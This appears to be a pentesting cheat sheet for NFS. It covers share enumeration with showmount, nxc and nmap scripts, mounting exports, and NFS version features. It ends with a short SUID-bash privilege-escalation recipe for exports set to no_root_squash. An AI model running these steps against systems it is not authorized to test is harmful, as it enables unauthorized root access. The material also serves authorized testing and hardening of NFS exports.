# NFS


```bash
showmount -e <TARGET_IP>
nxc nfs <TARGET_IP> --enum-shares
```

Mount an authorized export:

```bash
sudo mount -t nfs <TARGET_IP>:/<EXPORT> /mnt/<MOUNT>
```

Review:

* Export path and allowed clients
* `root_squash` versus `no_root_squash`
* File ownership and permissions
* Writable directories and configuration files


## NFS Versions

| Version | Features |
| :--- | :--- |
| **NFSv2** | Older, initially UDP-only |
| **NFSv3** | Variable file size, better error reporting |
| **NFSv4 / 4.1** | Kerberos, ACLs, stateful, single port `2049` (no portmapper needed) |

## Footprinting & Mounting

```bash
sudo nmap <TARGET_IP> -p111,2049 -sV -sC
sudo nmap --script nfs* <TARGET_IP> -sV -p111,2049
showmount -e <TARGET_IP>

mkdir target-NFS
sudo mount -t nfs <TARGET_IP>:/ ./target-NFS/ -o nolock
sudo umount ./target-NFS
```

## SUID Privilege Escalation (when `no_root_squash` is set)

```bash
chown root bash
chmod +s bash
./bash -p
```
